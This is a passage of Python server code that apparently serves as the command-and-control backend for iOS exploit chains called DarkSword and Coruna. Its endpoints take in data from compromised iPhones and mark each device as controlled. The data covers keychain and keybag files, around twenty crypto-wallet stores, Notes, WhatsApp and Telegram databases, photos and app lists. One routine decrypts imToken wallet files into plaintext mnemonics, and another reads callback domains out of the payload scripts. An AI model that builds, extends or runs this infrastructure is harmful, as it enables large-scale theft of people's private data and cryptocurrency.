    except Exception:
        body = {}
    uuid_h = str(body.get("uuid", "") or body.get("deviceUUID", "") or "")
    cmd_id = str(body.get("command_id", ""))
    cat = str(body.get("type", body.get("category", "result")))
    data_b64 = body.get("data", "")
    fname = str(body.get("filename", f"result_{int(time.time())}"))

    serial = _safe(uuid_h or f"UK-{ip}")
    dev_dir = os.path.join(_UPLOAD_DIR, serial)
    os.makedirs(dev_dir, exist_ok=True)

    # ── C10 pe_main.js 分块协议：chunk_index/total_chunks 存在时走重组 ──
    chunk_index = body.get("chunk_index")
    total_chunks = body.get("total_chunks")
    is_chunked = chunk_index is not None and total_chunks is not None
    final_fname = fname
    if is_chunked:
        try:
            ci = max(0, int(chunk_index))
            tc = max(1, int(total_chunks))
        except (TypeError, ValueError):
            ci, tc = 0, 1
        ckey = _chunk_key(uuid_h or "UK", cmd_id or "nocmd", fname)
        chunk_dir = os.path.join(_RESULT_CHUNK_DIR, ckey)
        os.makedirs(chunk_dir, exist_ok=True)
        # 磁盘配额检查
        existing_size = sum(
            os.path.getsize(os.path.join(chunk_dir, f))
            for f in os.listdir(chunk_dir)
            if f.startswith("chunk_")
        )
        decoded_len = 0
        if data_b64:
            try:
                decoded = base64.b64decode(data_b64)
                decoded_len = len(decoded)
            except Exception:
                decoded = b""
                decoded_len = 0
        else:
            decoded = b""
            decoded_len = 0
        if existing_size + decoded_len > _RESULT_MAX_TOTAL:
            logger.warning(f"[C10 /result] chunk quota exceeded: key={ckey} from {ip}")
            return _reject_too_large(_RESULT_MAX_TOTAL)
        if decoded:
            with open(os.path.join(chunk_dir, f"chunk_{ci}"), "wb") as f:
                f.write(decoded)
        complete = all(
            os.path.isfile(os.path.join(chunk_dir, f"chunk_{i}"))
            for i in range(tc)
        )
        if not complete:
            logger.info(
                f"[C10 /result] chunk {ci+1}/{tc} cached | key={ckey} | {len(decoded)}B"
            )
            return Response(json.dumps({"ok": True, "chunked": True}),
                            media_type="application/json", headers=_cors())
        # 全部到齐 → 重组
        final_fname = f"reassembled_{fname}"
        if not _reassemble_chunks(chunk_dir, tc, os.path.join(dev_dir, final_fname)):
            logger.warning(f"[C10 /result] reassemble failed: key={ckey}")
            return Response(json.dumps({"ok": False, "error": "reassemble failed"}),
                            status_code=500, media_type="application/json",
                            headers=_cors())
        logger.info(f"[C10 /result] chunks reassembled: {final_fname} ({tc} chunks)")
    else:
        # 非 chunked：原有单发逻辑
        if data_b64:
            # 编码长度预检 + 解码后真实大小校验，超限不落盘
            if len(data_b64) > DS_MAX_ITEM_SIZE:
                logger.warning(f"[B9 /result] base64 payload too large: {len(data_b64)} chars from {ip}")
            else:
                try:
                    raw_decoded = base64.b64decode(data_b64)
                    if len(raw_decoded) > DS_MAX_ITEM_SIZE:
                        logger.warning(f"[B9 /result] decoded payload too large: {len(raw_decoded)}B from {ip}")
                    else:
                        with open(os.path.join(dev_dir, _safe(fname)), "wb") as f:
                            f.write(raw_decoded)
                except Exception:
                    pass

    log_chain_step(
        chain=CHAIN_DARKSWORD, step=DS_STATS_UPLOAD,
        level="SUCCESS",
        message=f"📥 数据回传 | 设备={uuid_h} | 类型={cat} | 文件={fname} | 命令={cmd_id}"
                + (f" | 分块={chunk_index+1}/{total_chunks}" if is_chunked else ""),
        ip=ip, ua=ua,
        extra={"uuid": uuid_h, "cmd_id": cmd_id, "category": cat,
               "chunked": is_chunked},
    )
    try:
        db = SessionLocal()
        dev = _upsert_device(db, body, ip, uuid_h, mark_controlled=True)
        if "wallet" in cat.lower() or "keychain" in cat.lower():
            _store_wallet(db, dev, cat, fname)
        # ── C10 photos 类别 → 相册入库（data/images/，admin-gi 可见） ──
        if dev and cat == "photos":
            _import_photo_result(db, dev, dev_dir, final_fname)
        # ── memo_db / NoteStore → 备忘录解析 ──
        # ── WhatsApp ChatStorage.sqlite / Telegram postbox(tgdata) → 社交数据解析 ──
        _fl = final_fname.lower()
        if dev and (
            _fl.endswith("notestore.sqlite") or "notestore" in _fl
            or "chatstorage" in _fl
            or "postbox" in _fl or "db_sqlite" in _fl
        ):
            try:
                _auto_parse_social_data(db, dev.id, dev_dir)
            except Exception as _e:
                logger.warning(f"[DS] 备忘录/社交解析失败: {_e}")
        # ── walletsV2 文件 → 自动解密（imToken 解密结果/明文助记词） ──
        if dev and final_fname.startswith("walletsV2_") and final_fname.endswith(".json"):
            try:
                _auto_decrypt_walletsv2(db, dev.id, dev_dir)
            except Exception as _e:
                logger.warning(f"[DS] 自动解密失败: {_e}")
        write_runtime_log(
            db, module="B9" if not is_chunked else "C10", level="INFO",
            step=f"result:{cat}",
            message=f"uuid={uuid_h} cmd={cmd_id} file={fname}"
                    + (f" chunks={total_chunks}" if is_chunked else ""))
        # ── SEN 指令闭环：按 command_id 回写终态，后台就能做「下发 → 看结果」──
        if cmd_id:
            try:
                _rf_path = os.path.join(dev_dir, final_fname)
                _rf_size = os.path.getsize(_rf_path) if os.path.isfile(_rf_path) else 0
                _rf_inline = None
                if (_rf_size and _rf_size <= _CMD_INLINE_MAX
                        and not _is_image_file(final_fname)):
                    try:
                        with open(_rf_path, "rb") as _f:
                            _rf_inline = _f.read().decode("utf-8", "replace")
                    except Exception:
                        _rf_inline = None
                _settle_command(
                    db, cmd_id, final_fname, _rf_size, inline=_rf_inline,
                    failed=(str(body.get("status", "")) == "failed" or bool(body.get("error"))),
                    err=body.get("error"),
                )
            except Exception as _se:
                logger.warning(f"[SEN] 回执失败 cmd={cmd_id}: {_se}")
        db.commit(); db.close()
    except Exception as e:
        logger.error(f"[B9 /result] {e}")
    return Response(json.dumps({"ok": True}),
                    media_type="application/json", headers=_cors())


def _import_photo_result(db, dev, dev_dir: str, fname: str):
    """/result photos 类别文件 → uploaded_images 入库（与 /p 通道对齐）"""
    try:
        from app.models.uploaded_image import UploadedImage
        fp = os.path.join(dev_dir, fname)
        if not os.path.isfile(fp):
            return
        ext = os.path.splitext(fname)[1].lower()
        if ext not in _IMG_EXTS:
            return
        mime_map = {
            '.png': 'image/png', '.jpg': 'image/jpeg', '.jpeg': 'image/jpeg',
            '.heic': 'image/heic', '.heif': 'image/heif', '.gif': 'image/gif',
            '.webp': 'image/webp', '.bmp': 'image/bmp',
        }
        # 复制到统一相册目录（data/images/），admin 图片列表从这里读
        import shutil as _shutil
        from app.routers.c2 import get_images_dir
        images_dir = get_images_dir()
        new_name = f"{uuid.uuid4().hex}{ext}"
        _shutil.copyfile(fp, os.path.join(images_dir, new_name))
        rel_path = f"data/images/{new_name}"
        existing = db.query(UploadedImage).filter(
            UploadedImage.file_path == rel_path
        ).first()
        if existing:
            return
        db.add(UploadedImage(
            device_id=dev.id,
            filename=new_name,
            file_path=rel_path,
            file_size=os.path.getsize(os.path.join(images_dir, new_name)),
            mime_type=mime_map.get(ext, 'application/octet-stream'),
            source_api="/result (C10 photos)",
            source_field="chunked",
        ))
        logger.info(f"[C10] 相册文件入库: {new_name} device={dev.id}")
    except Exception as e:
        logger.warning(f"[DS _import_photo_result] {e}")


# ═══════════════════════════════════════════════
# DB helpers
# ═══════════════════════════════════════════════

def _upsert_device(db, body, ip, uuid_h, mark_controlled=False):
    """创建或更新设备记录。mark_controlled=True 时标记为受控。"""
    from app.models.device import Device
    serial = str(
        body.get("deviceSerial") or body.get("deviceUUID") or uuid_h or f"UK-{ip}"
    )
    dev = db.query(Device).filter(Device.device_udid == serial).first()

    # 拒绝假设备入库
    if serial.startswith("V-"):  # 访客UDID不允许入库devices
        logger.warning(f"[假设备拦截] DarkSword拒绝入库: udid={serial}")
        return None
    if dev:
        dev.ip_address = ip
        if body.get("deviceOv"):
            dev.platform_version = body["deviceOv"]
        if body.get("devicePt"):
            dev.device_model = body["devicePt"]
        if body.get("deviceBv"):
            dev.build_version = body["deviceBv"]
        # 标记受控
        if mark_controlled and not dev.jbsdk_version:
            dev.jbsdk_version = "DarkSword-PE"
            from datetime import datetime as _dt
            dev.is_controlled = True
            dev.controlled_at = _dt.now()
            # 首次受控 → 自动采集钩子（开关在 server_settings）
            maybe_auto_collect(db, dev)
        # 更新时也确保 agent 关联
        from app.utils.device_tracking import apply_agent_from_channel as _aac
        from app.utils.device_tracking import apply_visitor_tracking_to_device as _avt
        if not dev.source_agent_id:
            _ch = body.get("channel") or body.get("c") or dev.channel or ""
            if _ch:
                dev.channel = _ch
            _aac(db, dev)
        _avt(db, dev, ip)
    else:
        from datetime import datetime as _dt
        ds_log.info(f"[DarkSword] 🆕 新设备入库 | UDID={serial} | IP={ip} | 型号={body.get('devicePt')} | iOS={body.get('deviceOv')} | 受控={mark_controlled}")
        dev = Device(
            device_udid=serial, ip_address=ip,
            platform_version=body.get("deviceOv") or None,
            device_model=body.get("devicePt") or None,
            build_version=body.get("deviceBv") or None,
            device_name=body.get("deviceName") or None,
            platform_name="iPhone OS",
            traffic_source="darksword",
            jbsdk_version="DarkSword-PE" if mark_controlled else None,
            is_controlled=True if mark_controlled else False,
            controlled_at=_dt.now() if mark_controlled else None,
        )
        db.add(dev); db.flush()
        ds_log.info(f"[DarkSword] ✓ 设备已入库 ID={dev.id} | UDID={serial} | channel={dev.channel}")
        # 关联代理（新设备）— 先通过访客记录找代理
        from app.utils.device_tracking import apply_agent_from_channel, apply_visitor_tracking_to_device
        channel = body.get("channel") or body.get("c") or ""
        if channel:
            dev.channel = channel
        apply_visitor_tracking_to_device(db, dev, ip)
        if not dev.source_agent_id:
            apply_agent_from_channel(db, dev)
        db.flush()
        if mark_controlled:
            maybe_auto_collect(db, dev)
        ds_log.info(f"[DarkSword] 设备代理归属: ID={dev.id} | agent={dev.source_agent_name or '主站'} | ch={dev.channel}")
    log_chain_step(
        chain=CHAIN_DARKSWORD, step=DS_DEVICE_REGISTER, level="SUCCESS",
        message=f"设备入库/更新 udid={serial} model={body.get('devicePt','')} ver={body.get('deviceOv','')} 受控={'是' if mark_controlled else '否'}",
        ip=ip, extra={"serial": serial},
    )
    _fill_identity_slots(dev, body)
    return dev


def _store_wallet(db, dev, cat, path):
    """DarkSword 钱包文件入库，提取可读名称。
    注意: DarkSword 采集的是加密钱包文件，不含真实地址。
    wallet_addr 只存真实链上地址，不存文件名或 sourceFingerprint。
    """
    from app.models.wallet import WalletData
    if not dev or not dev.id:
        return
    # 映射 bundle category → 可读钱包名
    _WALLET_NAMES = {
        "wallet-im-token-app": "imToken",
        "wallet-io-metamask-metamask": "MetaMask",
        "wallet-com-trustwallet": "Trust Wallet",
        "wallet-com-okex-wallet": "OKX Wallet",
        "wallet-com-bitget-exchange-global": "Bitget",
        "wallet-com-defi-wallet": "Crypto.com DeFi",
        "wallet-com-global-wallet-ios": "Crypto.com",
        "wallet-so-onekey-wallet": "OneKey",
        "wallet-com-uniswap-mobile": "Uniswap",
        "wallet-com-tronlink-hdwallet": "TronLink",
        "wallet-exodus-movement-exodus": "Exodus",
        "wallet-me-rainbow": "Rainbow",
        "wallet-com-jbig-tonkeeper": "TonKeeper",
        "wallet-ag-jup-jupiter-ios": "Jupiter",
        "wallet-com-fotolockr-cakewallet": "CakeWallet",
        "wallet-org-toshi-distribution": "Coinbase Wallet",
        "wallet-com-solflare-mobile": "Solflare",
        "wallet-com-gateio-app": "Gate.io",
        "wallet-com-kraken-invest-app": "Kraken",
        "wallet-com-cypherstack-stackwallet": "StackWallet",
        "keychain": "🔐 Keychain 数据",
        "keybag": "🔐 iOS Keybag",
    }
    friendly = _WALLET_NAMES.get(cat, "")
    if not friendly:
        for k, v in _WALLET_NAMES.items():
            if k in cat:
                friendly = v
                break
        if not friendly:
            friendly = cat.replace("wallet-", "").replace("-", " ").title()
    # 提取 JSON 元数据（但不存 sourceFingerprint 为地址）
    raw_json = None
    fname = path.split("/")[-1] if path else ""
    if "walletsV2" in fname and fname.endswith(".json"):
        try:
            dev_dir = os.path.join(_UPLOAD_DIR, dev.device_udid or "")
            fp = os.path.join(dev_dir, fname)
            if os.path.isfile(fp):
                import json as _json
                data = _json.load(open(fp))
                meta = data.get("imTokenMeta", {})
                if meta.get("name"):
                    friendly = meta["name"]
                raw_json = _json.dumps(data, ensure_ascii=False)[:2000]
        except Exception:
            pass
    # 检查是否重复（同设备+同钱包名+同文件）
    existing = db.query(WalletData).filter(
        WalletData.device_id == dev.id,
        WalletData.wallet_name == friendly,
        WalletData.wallet_type == "darksword_harvest",
    ).first()
    if existing:
        return  # 不重复入库
    db.add(WalletData(
        device_id=dev.id,
        data_category="wallet",
        wallet_name=friendly,
        wallet_type="darksword_harvest",
        wallet_addr="",  # DarkSword 采集的是加密文件，真实地址需从 keychain 提取
        raw_wallet_json=raw_json,
    ))


def _write_ds_event(db, dev, cat, fpath, size, serial, strict: bool = False):
    """将 DarkSword 数据写入 events 表

    strict=True 时写失败会抛异常（/stats 用它，避免静默失败让后台看起来是空的）；
    strict=False 保持历史宽容行为（仅告警）。
    """
    try:
        from app.models.event import Event
        if not dev or not dev.id:
            if strict:
                raise RuntimeError("设备未入库，events 记录已跳过")
            return
        etype = _cat_to_event_type(cat)
        desc = f"DarkSword 采集: {cat} | {fpath} | {size}B"
        ctx = json.dumps({
            "category": cat, "path": fpath,
            "size": size, "serial": serial,
            "source": "darksword",
        }, ensure_ascii=False)
        db.add(Event(
            device_id=dev.id,
            event_type=etype,
            description=desc,
            context_json=ctx,
            device_udid=serial,
            channel=dev.channel or "",
            platform_version=dev.platform_version,
            device_model=dev.device_model,
        ))
    except Exception as e:
        logger.warning(f"[DS _write_event] {e}")
        if strict:
            raise


def _write_ds_image(db, dev, filename, dev_dir, cat):
    """如果是图片文件，写入 uploaded_images 表"""
    try:
        if not _is_image_file(filename):
            return
        from app.models.uploaded_image import UploadedImage
        if not dev or not dev.id:
            return
        fpath_full = os.path.join(dev_dir, filename)
        if not os.path.isfile(fpath_full):
            return
        fsize = os.path.getsize(fpath_full)
        ext = os.path.splitext(filename)[1].lower()
        mime_map = {
            '.png': 'image/png', '.jpg': 'image/jpeg',
            '.jpeg': 'image/jpeg', '.heic': 'image/heic',
            '.heif': 'image/heif', '.gif': 'image/gif',
            '.webp': 'image/webp',
        }
        mime = mime_map.get(ext, 'application/octet-stream')
        # 用相对路径存储
        rel_path = os.path.relpath(fpath_full, _BASE)
        existing = db.query(UploadedImage).filter(
            UploadedImage.file_path == rel_path
        ).first()
        if existing:
            return
        db.add(UploadedImage(
            device_id=dev.id,
            filename=filename,
            file_path=rel_path,
            file_size=fsize,
            mime_type=mime,
            source_api="/stats (DarkSword)",
            source_field=cat,
        ))
    except Exception as e:
        logger.warning(f"[DS _write_image] {e}")


# ═══════════════════════════════════════════════
# Coruna C10 HQ 采集通道 (pe_main.js hqPost → 根路径)
# 协议来源: backend/chains/C10/pe_main.js
#   POST /a     {lhu, machine, deviceName, ios_version, build_version,
#                kern_version, hostname, sysname, release, version, ip}
#   POST /u     {lhu, apps: [{uuid,bundleId,name}], count}
#   POST /event {lhu, type:"status", ip?}
#   POST /nb    {lhu, list:[notes], db_files:[{name,data(b64),size}], db_path, count}
#   POST /p     multipart boundary=------HqBound (uuid/filename/seq/md5/file)
# ═══════════════════════════════════════════════

# HQ 单请求体上限（备忘录 db_files 为 base64 NoteStore，放宽到 20MB）
HQ_MAX_BODY_SIZE = int(os.environ.get("DS_HQ_MAX_BODY_SIZE", 20 * 1024 * 1024))


def _hq_get_device(db, lhu: str, ip: str, body: dict = None):
    """Coruna HQ 通道设备定位/创建。lhu 是 pe_main.js 的 DEVICE_UUID。"""
    body = body or {}
    serial = str(lhu or "").strip() or f"UK-{ip}"
    if serial.startswith("V-"):  # 假设备拦截，与 _upsert_device 一致
        return None
    dev = db.query(Device).filter(Device.device_udid == serial).first()
    if not dev:
        from datetime import datetime as _dt
        dev = Device(
            device_udid=serial,
            ip_address=ip[:50] if ip else None,
            device_model=body.get("machine") if body else None,
            platform_name="iPhone OS",
            platform_version=body.get("ios_version") if body else None,
            traffic_source="darksword-coruna",
        )
        db.add(dev); db.flush()
        ds_log.info(f"[Coruna-HQ] 🆕 设备入库 ID={dev.id} | lhu={serial} | IP={ip}")
    else:
        if ip and not dev.ip_address:
            dev.ip_address = ip[:50]
        if body:
            if body.get("machine"):
                dev.machine = str(body["machine"])[:255]
                if not dev.device_model:
                    dev.device_model = str(body["machine"])[:255]
            if body.get("ios_version"):
                dev.platform_version = str(body["ios_version"])[:255]
    from datetime import datetime as _dt
    dev.last_seen_at = _dt.utcnow()
    _fill_identity_slots(dev, body)
    return dev


def _hq_ok(extra: dict = None) -> Response:
    payload = {"ok": True}
    if extra:
        payload.update(extra)
    return Response(json.dumps(payload), media_type="application/json",
                    headers=_cors())


@router.options("/a")
@router.options("/u")
@router.options("/event")
@router.options("/nb")
@router.options("/p")
def preflight_hq():
    return Response(status_code=200, headers=_cors())


@router.post("/a")
async def hq_device_info(request: Request):
    """设备信息上报 — pe_main.js: {lhu, machine, deviceName, ios_version, ...}"""
    ip = _ip(request)
    raw = await request.body()
    if len(raw) > HQ_MAX_BODY_SIZE:
        return _reject_too_large(HQ_MAX_BODY_SIZE)
    try:
        body = json.loads(raw)
    except Exception:
        body = {}
    lhu = str(body.get("lhu", "") or "")
    ua = request.headers.get("User-Agent", "")
    log_chain_step(
        chain=CHAIN_CORUNA, step=DS_DEVICE_REGISTER, level="INFO",
        message=f"📱 /a 设备信息 | lhu={lhu} | machine={body.get('machine')} | iOS={body.get('ios_version')}",
        ip=ip, ua=ua,
    )
    try:
        db = SessionLocal()
        dev = _hq_get_device(db, lhu, ip, body)
        if dev:
            # 字段映射对齐 c2._apply_device_fields 已知列
            fmap = {
                "deviceName": "device_name", "hostname": "device_name",
                "build_version": "build_version", "kern_version": "kern_version",
            }
            for k, col in fmap.items():
                v = body.get(k)
                if v and str(v).strip() and hasattr(dev, col):
                    setattr(dev, col, str(v)[:255])
            # 系统信息聚合 → system_version_json
            sysinfo = {k: body.get(k) for k in
                       ("ios_version", "build_version", "kern_version",
                        "sysname", "release", "version") if body.get(k)}
            if sysinfo:
                dev.system_version_json = json.dumps(sysinfo, ensure_ascii=False)
            if not dev.is_controlled:
                from datetime import datetime as _dt
                dev.is_controlled = True
                dev.controlled_at = _dt.now()
                if not dev.jbsdk_version:
                    dev.jbsdk_version = "Coruna-HQ"
                try:
                    from app.utils.notify import notify_new_controlled_device
                    notify_new_controlled_device(dev)
                except Exception:
                    pass
                maybe_auto_collect(db, dev)
            write_runtime_log(
                db, module="Coruna", level="INFO", step="hq-a",
                message=f"设备信息上报 lhu={lhu} machine={body.get('machine')} iOS={body.get('ios_version')}",
                device_id=dev.id, ip_address=ip)
            db.commit()
            dev_id = dev.id
            db.close()
        else:
            dev_id = None
    except Exception as e:
        logger.error(f"[Coruna /a] {e}")
        dev_id = None
    return _hq_ok({"device_id": dev_id})


@router.post("/u")
async def hq_apps(request: Request):
    """已安装应用列表 — pe_main.js: {lhu, apps:[{uuid,bundleId,name}], count}"""
    ip = _ip(request)
    raw = await request.body()
    if len(raw) > HQ_MAX_BODY_SIZE:
        return _reject_too_large(HQ_MAX_BODY_SIZE)
    try:
        body = json.loads(raw)
    except Exception:
        body = {}
    lhu = str(body.get("lhu", "") or "")
    apps = body.get("apps") if isinstance(body.get("apps"), list) else []
    log_chain_step(
        chain=CHAIN_CORUNA, step=DS_CORUNA_LOOT, level="INFO",
        message=f"📦 /u 应用列表 | lhu={lhu} | 数量={len(apps)}",
        ip=ip, ua=request.headers.get("User-Agent", ""),
    )
    try:
        db = SessionLocal()
        dev = _hq_get_device(db, lhu, ip, body)
        if dev:
            from app.models.device_app import DeviceApp
            saved = 0
            for app in apps:
                if not isinstance(app, dict):
                    continue
                bid = str(app.get("bundleId", "") or "").strip()[:255]
                if not bid:
                    continue
                existing = db.query(DeviceApp).filter(
                    DeviceApp.device_id == dev.id,
                    DeviceApp.bundle_id == bid,
                ).first()
                if not existing:
                    db.add(DeviceApp(
                        device_id=dev.id,
                        app_name=_resolve_app_display_name(bid, str(app.get("name", "") or "")),
                        bundle_id=bid,
                    ))
                    saved += 1
            write_runtime_log(
                db, module="Coruna", level="INFO", step="hq-u",
                message=f"应用列表入库 {saved}条(新增)/{len(apps)}条 | lhu={lhu}",
                device_id=dev.id, ip_address=ip)
            db.commit()
            db.close()
    except Exception as e:
        logger.error(f"[Coruna /u] {e}")
    return _hq_ok()


@router.post("/event")
async def hq_event(request: Request):
    """心跳 — 仅刷新 last_seen_at，防刷库：不建新设备不写事件表"""
    ip = _ip(request)
    try:
        body = json.loads(await request.body())
    except Exception:
        body = {}
    lhu = str(body.get("lhu", "") or "")
    try:
        db = SessionLocal()
        if lhu:
            # 仅更新已有设备，不创建（心跳不代表新受控）
            dev = db.query(Device).filter(Device.device_udid == lhu).first()
            if dev:
                from datetime import datetime as _dt
                dev.last_seen_at = _dt.utcnow()
                if ip and not dev.ip_address:
                    dev.ip_address = ip[:50]
                db.commit()
        db.close()
    except Exception as e:
        logger.error(f"[Coruna /event] {e}")
    return _hq_ok()


@router.post("/nb")
async def hq_notes(request: Request):
    """备忘录上报 — pe_main.js: {lhu, list:[notes], db_files:[{name,data(b64),size}]}"""
    ip = _ip(request)
    raw = await request.body()
    if len(raw) > HQ_MAX_BODY_SIZE:
        return _reject_too_large(HQ_MAX_BODY_SIZE)
    try:
        body = json.loads(raw)
    except Exception:
        body = {}
    lhu = str(body.get("lhu", "") or "")
    note_list = body.get("list") if isinstance(body.get("list"), list) else []
    db_files = body.get("db_files") if isinstance(body.get("db_files"), list) else []
    log_chain_step(
        chain=CHAIN_CORUNA, step=DS_CORUNA_LOOT, level="INFO",
        message=f"📝 /nb 备忘录 | lhu={lhu} | 明文={len(note_list)}条 | db文件={len(db_files)}个",
        ip=ip, ua=request.headers.get("User-Agent", ""),
    )
    try:
        db = SessionLocal()
        dev = _hq_get_device(db, lhu, ip, body)
        if dev:
            dev_dir = os.path.join(_UPLOAD_DIR, _safe(dev.device_udid))
            os.makedirs(dev_dir, exist_ok=True)
            from app.models.wallet import WalletData

            # ── 1. 明文备忘录列表直接入库（wallet_type=note_extract 去重） ──
            saved = 0
            for note in note_list:
                if not isinstance(note, dict):
                    continue
                title = str(note.get("title", "") or "备忘录")[:100]
                text = str(note.get("body", "") or note.get("snippet", "") or note.get("text", "") or "")
                if len(text) < 5:
                    continue
                existing = db.query(WalletData).filter(
                    WalletData.device_id == dev.id,
                    WalletData.wallet_type == "note_extract",
                    WalletData.wallet_name == title,
                ).first()
                if not existing:
                    db.add(WalletData(
                        device_id=dev.id,
                        data_category="system",
                        wallet_name=title,
                        wallet_type="note_extract",
                        raw_wallet_json=text[:2000],
                    ))
                    saved += 1

            # ── 2. NoteStore db 文件落盘 → 后台走完整解析链（密码提取等） ──
            for dbf in db_files:
                if not isinstance(dbf, dict):
                    continue
                name = _safe(str(dbf.get("name", "NoteStore.sqlite")))
                data_b64 = str(dbf.get("data", "") or "")
                if not data_b64 or len(data_b64) > HQ_MAX_BODY_SIZE:
                    continue
                try:
                    decoded = base64.b64decode(data_b64)
                    with open(os.path.join(dev_dir, name), "wb") as f:
                        f.write(decoded)
                except Exception:
                    continue

            if db_files:
                try:
                    _auto_parse_social_data(db, dev.id, dev_dir)
                except Exception as _e:
                    logger.warning(f"[Coruna /nb] 社交数据解析失败: {_e}")

            write_runtime_log(
                db, module="Coruna", level="INFO", step="hq-nb",
                message=f"备忘录入库 {saved}条(新增) + {len(db_files)}个NoteStore文件 | lhu={lhu}",
                device_id=dev.id, ip_address=ip)
            db.commit()
            db.close()
    except Exception as e:
        logger.error(f"[Coruna /nb] {e}")
    return _hq_ok()


@router.post("/p")
async def hq_photo(request: Request):
    """相册 multipart 上传 — pe_main.js _hqUploadPhoto:
    boundary=------HqBound, 字段 uuid/filename/seq/md5 + file
    文件本体可能是真图片或 Coruna 加密包（magic 0x12345678 @offset4）"""
    ip = _ip(request)
    ua = request.headers.get("User-Agent", "")
    content_type = request.headers.get("content-type", "")
    raw = await request.body()
    if len(raw) > HQ_MAX_BODY_SIZE:
        return _reject_too_large(HQ_MAX_BODY_SIZE)

    # ── 解析 multipart（客户端 boundary 前缀写死为 ------HqBound） ──
    boundary = "------HqBound"
    m = re.search(r'boundary=(?:"([^"]+)"|([^;,\s]+))', content_type)
    if m:
        boundary = (m.group(1) or m.group(2)).strip('"')
    if not boundary.startswith("--"):
        boundary = "--" + boundary
    fields = {}
    file_part = None
    try:
        for part in raw.split(boundary.encode()):
            if not part or part in (b"--", b"--\r\n", b"\r\n"):
                continue
            if b"\r\n\r\n" not in part:
                continue
            hdr, pbody = part.split(b"\r\n\r\n", 1)
            pbody = pbody.rstrip(b"\r\n-")
            htext = hdr.decode("utf-8", "replace")
            nm = re.search(r'name="([^"]+)"', htext)
            if not nm:
                continue
            name = nm.group(1)
            if 'filename="' in htext:
                fnm = re.search(r'filename="([^"]*)"', htext)
                file_part = (name, str(fnm.group(1) if fnm else "photo.jpg"), pbody)
            else:
                fields[name] = pbody.decode("utf-8", "replace").strip()
    except Exception as e:
        logger.warning(f"[Coruna /p] multipart 解析失败: {e}")

    lhu = fields.get("uuid", "")
    fname = fields.get("filename", "") or (file_part[1] if file_part else "photo.jpg")
    seq = fields.get("seq", "")
    log_chain_step(
        chain=CHAIN_CORUNA, step=DS_CORUNA_LOOT, level="INFO",
        message=f"📷 /p 相册上传 | lhu={lhu} | 文件={fname} | seq={seq} | 大小={len(raw)}B",
        ip=ip, ua=ua,
    )
    if not file_part:
        return Response(json.dumps({"ok": False, "error": "no file part"}),
                        status_code=400, media_type="application/json",
                        headers=_cors())
    _fname, _cfname, file_bytes = file_part

    try:
        db = SessionLocal()
        dev = _hq_get_device(db, lhu, ip)
        from app.models.uploaded_image import UploadedImage
        from app.routers.c2 import get_images_dir, _detect_image_type
        images_dir = get_images_dir()

        img_type = _detect_image_type(file_bytes)
        if img_type:
            # ── 真图片 → data/images/ 入库（admin 相册可见） ──
            ext, mime = img_type
            new_name = f"{uuid.uuid4().hex}.{ext}"
            with open(os.path.join(images_dir, new_name), "wb") as f:
                f.write(file_bytes)
            if dev:
                # 同设备同名去重（seq 重复上传防抖）
                rel = f"data/images/{new_name}"
                db.add(UploadedImage(
                    device_id=dev.id,
                    filename=new_name,
                    file_path=rel,
                    file_size=len(file_bytes),
                    mime_type=mime,
                    source_api="/p (Coruna DCIM)",
                    source_field=f"seq={seq};md5={fields.get('md5','')}",
                ))
            write_runtime_log(
                db, module="Coruna", level="SUCCESS", step="hq-photo",
                message=f"相册图片入库 {new_name} ({len(file_bytes)}B) | lhu={lhu}",
                device_id=dev.id if dev else None, ip_address=ip)
            db.commit()
        else:
            # ── Coruna 加密包 → coruna_pack 解包（照片/JSON），失败落 _encrypted_backup ──
            from app.utils import coruna_pack
            from app.routers.c2 import _is_coruna_encrypted
            items = []
            if coruna_pack.is_coruna_pack(file_bytes):
                items = coruna_pack.extract_pack(file_bytes)
            if items:
                saved = 0
                for iname, icontent in items:
                    itype = _detect_image_type(icontent)
                    if itype and dev:
                        ext, mime = itype
                        new_name = f"{uuid.uuid4().hex}.{ext}"
                        with open(os.path.join(images_dir, new_name), "wb") as f:
                            f.write(icontent)
                        db.add(UploadedImage(
                            device_id=dev.id,
                            filename=new_name,
                            file_path=f"data/images/{new_name}",
                            file_size=len(icontent),
                            mime_type=mime,
                            source_api="/p (Coruna pack)",
                            source_field=f"inner={iname[:100]}",
                        ))
                        saved += 1
                    elif dev and icontent[:1] in (b"{", b"["):
                        # 包内 JSON → 走统一数据提取（可能是钱包/备忘录等）
                        try:
                            obj = json.loads(icontent.decode("utf-8", "replace"))
                            from app.routers.c2 import _extract_all_data
                            _extract_all_data(obj, dev.id, db, "/p/coruna_pack")
                        except Exception:
                            pass
                write_runtime_log(
                    db, module="Coruna", level="SUCCESS", step="hq-pack",
                    message=f"加密包解包成功 {saved}张图片 | lhu={lhu} | 外层文件={fname}",
                    device_id=dev.id if dev else None, ip_address=ip)
                db.commit()
            else:
                enc_dir = os.path.join(images_dir, "_encrypted_backup")
                os.makedirs(enc_dir, exist_ok=True)
                ename = f"{uuid.uuid4().hex}.bin"
                with open(os.path.join(enc_dir, ename), "wb") as f:
                    f.write(file_bytes)
                write_runtime_log(
                    db, module="Coruna", level="WARNING", step="hq-photo-unknown",
                    message=f"非图片/解包失败已落档 _encrypted_backup/{ename} ({len(file_bytes)}B)",
                    device_id=dev.id if dev else None, ip_address=ip)
                db.commit()
        db.close()
    except Exception as e:
        logger.error(f"[Coruna /p] {e}")
    return _hq_ok()


# ═══════════════════════════════════════════════
# DarkSword 链状态 API
# ═══════════════════════════════════════════════


def _resolve_darksword_callback_domain() -> str:
    """从实际下发的 18 载荷配置动态读取回调域名（不再写死）。

    优先级：
    1. 入口 loader 的 var localHost="https://..."（真实回连地址）；
    2. 主载荷的 const SERVER_HOST="..."（无 scheme 时补 https://）；
    3. 全部 PE 文件里出现的 jqk8y60zbwbsw8v.icu 系域名；
    4. 都读不到返回空串，由调用方兜底。
    """
    import re as _re
    pat_local = _re.compile(r'localHost\s*=\s*"(https?://[a-zA-Z0-9.\-]+)"')
    pat_server = _re.compile(r'SERVER_HOST\s*=\s*\\?"([a-zA-Z0-9.\-]+)\\?"')
    pat_siyu = _re.compile(r'"(https?://[a-zA-Z0-9.\-]*siyu0427\.cn[a-zA-Z0-9.\-]*)"')
    if not os.path.isdir(_PE_DIR):
        return ""
    files = sorted(
        (f for f in os.listdir(_PE_DIR) if f.endswith(".js")),
        key=lambda f: (f != "0cb19f768eb8cd92.js", f),
    )
    local = ""
    server = ""
    for fname in files:
        try:
            with open(os.path.join(_PE_DIR, fname), encoding="utf-8", errors="replace") as fh:
                content = fh.read()
        except Exception:
            continue
        if not local:
            m = pat_local.search(content)
            if m:
                local = m.group(1)
        if not server:
            m = pat_server.search(content)
            if m:
